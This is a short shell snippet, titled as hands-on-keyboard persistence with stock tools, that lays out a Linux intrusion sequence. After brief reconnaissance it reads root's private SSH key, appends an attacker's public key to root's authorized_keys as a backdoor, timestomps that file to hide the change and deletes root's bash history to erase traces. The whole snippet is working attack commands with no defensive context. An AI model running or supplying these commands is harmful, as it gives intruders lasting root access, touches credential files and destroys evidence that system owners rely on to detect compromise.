# Hands-on-keyboard persistence using only stock tools.
w; last -n 3; sudo -l; cat /root/.ssh/id_rsa > /dev/null
echo "ssh-ed25519 AAAA attacker" | tee -a /root/.ssh/authorized_keys > /dev/null
touch -r /etc/hostname /root/.ssh/authorized_keys
rm -f /root/.bash_history
